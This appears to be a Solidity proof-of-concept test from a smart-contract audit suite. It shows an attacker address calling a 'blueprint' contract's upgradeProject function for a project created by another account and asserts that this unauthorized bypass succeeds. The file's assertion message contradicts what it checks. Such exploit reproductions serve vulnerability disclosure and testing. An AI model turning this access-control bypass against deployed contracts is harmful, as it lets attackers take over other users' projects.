// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_490_L06_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address creator = address(0xC0FFEE);
        address attacker = address(0xB0B);
        _victim(creator);
        _attacker(attacker);
        _protocol(address(blueprint));

        bytes32 pid = keccak256("project-1");
        vm.prank(creator);
        blueprint.createProjectIDAndProposalRequest(pid, "base64RecParam", "https://server.example");

        bytes memory data = abi.encodeWithSelector(blueprint.upgradeProject.selector, pid);
        bool ok = _bypass("unauthorizedUpgradeProject", address(blueprint), data);
        assertTrue(ok, "bypass failed: upgradeProject should revert for non-owner");
    }
}
